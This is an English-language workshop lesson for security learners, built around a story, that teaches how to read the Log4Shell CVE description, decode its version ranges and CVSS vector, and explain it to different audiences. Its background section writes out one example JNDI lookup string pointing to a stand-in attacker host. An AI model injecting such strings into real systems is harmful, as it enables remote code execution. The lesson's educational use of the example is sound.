# English Week 9, Day 3: Workshop: Read a Real CVE and Explain It

**Type:** Workshop (practical)
**Time:** about 1 hour 30 minutes
**You need:** your English notebook, two highlighters (or pens of different colours), a phone to record yourself, a computer (optional: to look at the real CVE record and the Apache Log4j security page)

---

## Yesterday, today, tomorrow

- **Yesterday:** reading technical documents: READMEs, man pages, the **CVE sentence** (*[bug] in [component] in [product] [versions] allows [attacker] to [impact] via [method]*), **version ranges** (*before* vs *through*), **CVSS** vectors, and the six parts of an **advisory**. Bilal read *through* as *to*, and Dan caught it.
- **Today:** the workshop. You'll read the official description of one of the most serious vulnerabilities in the history of the internet, **Log4Shell** (CVE-2021-44228). You'll decode it, then explain it three times: to the SOC, to a developer, and to a manager. Then out loud, to someone who isn't technical at all.
- **Tomorrow:** 20 practice exercises.

## Our story: The weekend (English, Chapter 43)

On Thursday evening, before she went home, Marta had given Bilal his homework for the weekend: one CVE number, written on a sticky note.

> ***CVE-2021-44228. Read it. Understand it. Explain it to someone who isn't technical.***

"Why this one?" he'd asked.

Marta had been quiet for a moment. "Because I didn't sleep for three days," she said. "December 2021. I was at my last company. On Friday afternoon, someone posted it on the internet. By Friday evening, attackers were scanning every server in the world. By Saturday, we'd found it in forty-one of our applications. Some of them we didn't even know we had." She'd put her coat on. "It was the first time I understood that most of security is reading. The people who read the advisory properly on Friday night had a bad weekend. The people who didn't had a bad year."

Now it was Saturday morning, and Bilal was at the kitchen table with the CVE description, two highlighters and a mug of chai. He had one eye on his phone. In Mardan, it was early afternoon, and Ayesha's computer competition had started at ten.

The description was 103 words long. The first time he read it, he understood about half. The second time, he skimmed, then scanned, then chunked it, and highlighted the noun stacks in yellow and the dangerous small words in pink. *Through. Excluding. When. Not.* By the fourth time, he understood it.

Then Jake came in, in his dressing gown, looking for cereal.

"What's that?" said Jake. "It's Saturday."

"Homework," said Bilal. "I have to explain it to someone who isn't technical."

Jake sat down. "I'm the least technical person in this house," he said, with some pride. "Go on. Explain it."

Bilal opened his mouth to start with *Apache Log4j2 2.0-beta9 through 2.15.0*, and stopped. Jake would leave the room before the end of the version number.

He thought of the water-pipe analogy from Week 3, when he'd explained his home network to the housemates. *Start with something they already know.*

"Okay," he said. "Imagine a hotel receptionist. Every time a guest says something, the receptionist writes it in a big book. That's a **log**. Every computer system keeps one."

"Okay," said Jake.

"Now imagine the receptionist has a strange habit. If a guest says: *Go to this address and follow the instructions you find there*, the receptionist doesn't just **write** it in the book. They **go** to the address, and **do** what the instructions say."

Jake frowned. "That's a terrible receptionist."

"Yes," said Bilal. "And in December 2021, the world found out that millions of computer systems had that receptionist."

Jake put his spoon down.

> **Big question for you:** Marta says the people who read the advisory properly on Friday night had a bad weekend, and the people who didn't had a bad year. Reading carefully took time and stopped her sleeping. Not reading carefully cost much more, but later. Why is it so hard for people (and organisations) to spend time now to avoid a much bigger cost later? Have you seen this in your own work or studies?

---

## How to work today

1. Do the tasks **in order**. Each task uses the one before.
2. Use two colours: **yellow** for noun stacks and technical terms, **pink** for the dangerous small words (*not, only, through, excluding, when, from*).
3. Don't look at the answers until you've finished Task 3.
4. Record yourself in Task 4.
5. Self-mark out of 10 at the end.

---

## Background (read this first)

You don't need to be a Java developer to understand Log4Shell. You need five facts:

- **Log4j** is a free, very popular **logging library** for Java, made by the Apache Software Foundation. Thousands of applications use it to write their **logs**: records of what happened (*user Amira logged in; request from 198.51.100.23*).
- Logs often contain text that **users send**: a username, a search term, the name of their browser (the *User-Agent*).
- Log4j had a feature called **lookups**: if a log message contained a special pattern like `${...}`, Log4j would **replace** it with a value. For example, `${java:version}` became the Java version.
- One kind of lookup used **JNDI** (Java Naming and Directory Interface), which can fetch objects from other servers, for example from an **LDAP** directory server.
- So if an attacker could get a string like `${jndi:ldap://attacker.example/x}` into a log message, Log4j would contact the attacker's server, fetch what it found there, and could **run** it.

---

## Task 1: Skim and scan (15 minutes)

Here is the official description from the CVE record. Don't read it in detail yet. Give yourself **two minutes** to skim and scan, and answer the questions below.

> ***CVE-2021-44228***
>
> *Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker controlled LDAP and other JNDI related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled. From log4j 2.15.0, this behavior has been disabled by default. From version 2.16.0 (along with 2.12.2, 2.12.3, and 2.3.1), this functionality has been completely removed. Note that this vulnerability is specific to log4j-core and does not affect log4net, log4cxx, or other Apache Logging Services projects.*
>
> (Source: the official CVE record for CVE-2021-44228, cve.org. CVSS 3.1 base score: **10.0 Critical**, vector `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`.)

**Scan for these facts:**

(a) Which **product** is affected?
(b) What is the **first** affected version, and the **last**?
(c) Which **three** versions inside that range are **not** affected?
(d) Which **attacker** can exploit it? (Find the phrase that starts *An attacker who...*)
(e) What can the attacker **do**?
(f) In which version was the dangerous functionality **completely removed**?
(g) Name **one** related product that is **not** affected.
(h) What is the CVSS score, and what severity is that?

---

## Task 2: Decode it (25 minutes)

Now read it in **detail**. Copy the description into your notebook, leaving a blank line after each sentence.

**1. Chunk it.** Draw a `/` between the chunks of each sentence. Example:

> *An attacker / who can control log messages or log message parameters / can execute arbitrary code / loaded from LDAP servers / when message lookup substitution is enabled.*

**2. Noun stacks.** Highlight these in yellow, and explain each one by reading from the right (Day 1, Part 5):

| Noun stack | Head noun | Meaning |
|---|---|---|
| *JNDI features* | | |
| *log message parameters* | | |
| *JNDI related endpoints* | | |
| *message lookup substitution* | | |
| *security releases* | | |

**3. The dangerous small words.** Highlight these in pink, and explain what each one does to the meaning: ***through***, ***excluding***, ***do not***, ***when***, ***by default***, ***completely***, ***only*** (hint: there's no *only*, but there's a word that does the same job in the last sentence: find it).

**4. Fill in the CVE sentence.** The Log4Shell description doesn't follow the pattern perfectly, but you can still find every part:

| Part | Log4Shell |
|---|---|
| Component | |
| Product + versions | |
| What's wrong | |
| Attacker | |
| Impact | |
| Method / condition | |

**5. The CVSS vector.** Explain each code in plain English (Day 2, Part 4): `AV:N / AC:L / PR:N / UI:N / S:C / C:H / I:H / A:H`. Why do you think this got the **maximum** score?

**6. The two fixes.** The description mentions **two** versions: 2.15.0 (*disabled by default*) and 2.16.0 (*completely removed*). What's the difference between *disabled by default* and *completely removed*? Which is safer, and why? (Hint: who can change a default?)

---

## Task 3: Explain it three times (25 minutes)

The same vulnerability, for three different readers. This is one of the most important skills in Part 2: changing your English for your **reader**.

**(a) For the SOC: the one-line note** (Day 2's skill tip). Imagine it's Friday 10 December 2021, and Northstar has Java applications.

> ***Affected: ... Fix: ... Workaround: ... Urgent: ...***

**(b) For a developer (Dan): 60 to 80 words.** Technical words are fine. Be exact about versions. Say what he must do. Use modals: *must, should*.

**(c) For a non-technical manager (Graham, Head of Finance): 60 to 80 words.** No version numbers. No *JNDI*, *LDAP*, *library* or *arbitrary code*. Use an **analogy**. Say what it means for the company, how serious it is, and what you're doing about it. Use the careful future (Week 6): *We're going to..., We expect to...*

**Check each one:**
- [ ] Is it right for **this** reader? (Would Graham understand every word? Would Dan find it exact enough?)
- [ ] Is the most important thing **first**?
- [ ] Did I use the four-pass proofreading method (Week 7)?
- [ ] Are the versions correct? (Read *through* and *excluding* again!)

---

## Task 4: Say it: the History student test (15 minutes)

1. **Prepare** a 60-second spoken explanation of Log4Shell for someone like Jake: no technical words at all, one analogy, and a clear ending (*why it mattered*).
2. **Record** it.
3. **Listen**, and check:
   - Did I use **any** technical words without explaining them?
   - Did the analogy fit? Could someone repeat it to a friend?
   - Did I finish with *why it mattered*?
4. **Record again**, with one thing better.

If you can, play it to a real non-technical person. Ask them to explain it **back** to you. If they can, you've passed the test.

Write in [PROGRESS.md](../PROGRESS.md), "My recordings": *Week 9, Log4Shell for a non-technical listener, 1 minute, one thing to improve: ....*

---

## Task 5: Your own CVE (optional, 10 minutes)

Go to cve.org or nvd.nist.gov, and find a CVE from **this month** for a product you know. Do Task 1 (scan for product, versions, attacker, impact, CVSS) and Task 3(c) (explain it for a manager). Keep it in your notebook. In Week 15, you'll write longer summaries like this.

---

## Workshop self-mark (out of 10)

| Area | 0 | 1 | 2 |
|---|---|---|---|
| **Scanning** (Task 1) | fewer than 5 correct | 5 or 6 correct | 7 or 8 correct, in two minutes |
| **Decoding** (Task 2) | many parts missing | most parts right | chunks, noun stacks, small words and the CVE sentence all right |
| **Versions** (Tasks 1 to 3) | wrong range | right range, but forgot the exclusions | exact: 2.0-beta9 through 2.15.0, except 2.12.2, 2.12.3, 2.3.1 |
| **Three readers** (Task 3) | one version for everyone | readers are different, but some jargon in (c) | right for each reader; most important thing first |
| **Speaking** (Task 4) | did not record | recorded once | recorded twice; no jargon; clear analogy |

**My mark: ____ / 10.** Write it in PROGRESS.md.

---

## Checklist: tick when done

- [ ] Read the background facts.
- [ ] Scanned the description and found all eight facts.
- [ ] Chunked it, explained the noun stacks and the dangerous small words.
- [ ] Filled in the CVE sentence and explained the CVSS vector.
- [ ] Explained the difference between *disabled by default* and *completely removed*.
- [ ] Wrote three explanations for three readers.
- [ ] Recorded a 60-second explanation twice.
- [ ] Self-marked out of 10 and wrote it in PROGRESS.md.

## Skill tip

**Explain it, then you'll know if you understand it.** You can read a CVE four times and still not really understand it. The test is to explain it to someone else, in your own words, without looking. Where you get stuck, that's where your understanding has a hole. Go back and read **that** part again. Teachers, doctors and engineers all use this trick. (It's sometimes called the **Feynman technique**, after the physicist Richard Feynman.)

## Study tip

**Collect analogies.** In Week 3, Bilal started collecting analogies (the water pipe for bandwidth). Today he found another one: the receptionist for Log4Shell. Make a page in your notebook called **My analogies**: for each security idea (firewall, phishing, encryption, MFA, ransomware, a vulnerability, a patch), write one analogy that a non-technical person would understand. You'll need this page in **Week 20**, when you present to a board.

---

## Connections: how today links to everything else

- **Days 1 and 2:** skim, scan, chunks, noun stacks, dangerous small words, the CVE sentence, version ranges, CVSS. You used them all today.
- **Week 3:** the *History student test* and analogies. Today, a harder test.
- **Week 6:** risk and careful promises. Task 3(c) needs both.
- **Week 10:** next week, **joining ideas** (*because, however, although, so that*). Your explanations will become smoother.
- **Week 20:** presentations to non-technical people. Every analogy you collect now will help you then.

## End of English, Chapter 43

Bilal finished the receptionist explanation. Jake listened to the end, then asked three questions, all of them good. *Why would anyone build it like that? How did they find out? Did people's bank details get stolen?* Bilal answered the first two. For the third, he said, "Some companies were attacked. But I don't know exactly what was stolen, and where. I'd have to read more." Jake nodded, as if that was the most sensible answer he'd heard all week.

Then Jake explained it back, to Lin, who had just come in. He got the receptionist right. He got *log* right. He called JNDI "the address thing", which, Bilal decided, was close enough.

"So the receptionist does whatever the message says," said Lin, "because nobody told it not to?"

"Because nobody **thought** to tell it not to," said Bilal.

Lin thought about this. "In engineering," she said, "we call that a design flaw. The machine did exactly what it was designed to do. The design was the problem."

At 14:20, Bilal's phone buzzed. A photo from Ayesha: a certificate, slightly crooked, held up in front of a whiteboard in her school hall. He zoomed in.

***Mardan District Schools Computer Competition 2026. Second Place.***

And then a message:

> *Second!!! First was a boy from Peshawar with a robot. Judges wrote a paper about my website. It is in English. I will read it tonight. You will help me if I don't understand?*

He typed: *No. I'll teach you how to read it. Skim first.*

Then he deleted it, and wrote: ***Second place!!! I'm so proud of you. Yes. Call me tomorrow, and we'll read it together.***

Some lessons could wait one day.

---

## A word for you before you sleep

Today you read the official description of a vulnerability that kept thousands of security professionals awake for a week, and you understood it: the versions, the attacker, the impact, the two fixes, and the small words that changed everything. Then you explained it three different ways. That's not "learning English" any more. That's doing the job, in English. Tomorrow: practice.

---

## Notes (hard words explained)

- **Logging library:** a piece of code that other programs use to write logs, so each developer doesn't have to write their own.
- **Lookup / substitution:** replacing a special pattern in text with a real value. `${java:version}` → `11.0.12`.
- **Endpoint:** in networking, a server or service that a program connects to. (In other contexts, an *endpoint* can also mean a laptop, phone or server that a security tool protects.)
- **Design flaw:** a problem in how something was designed, not a mistake in how it was built. The system works exactly as designed, but the design itself is unsafe.
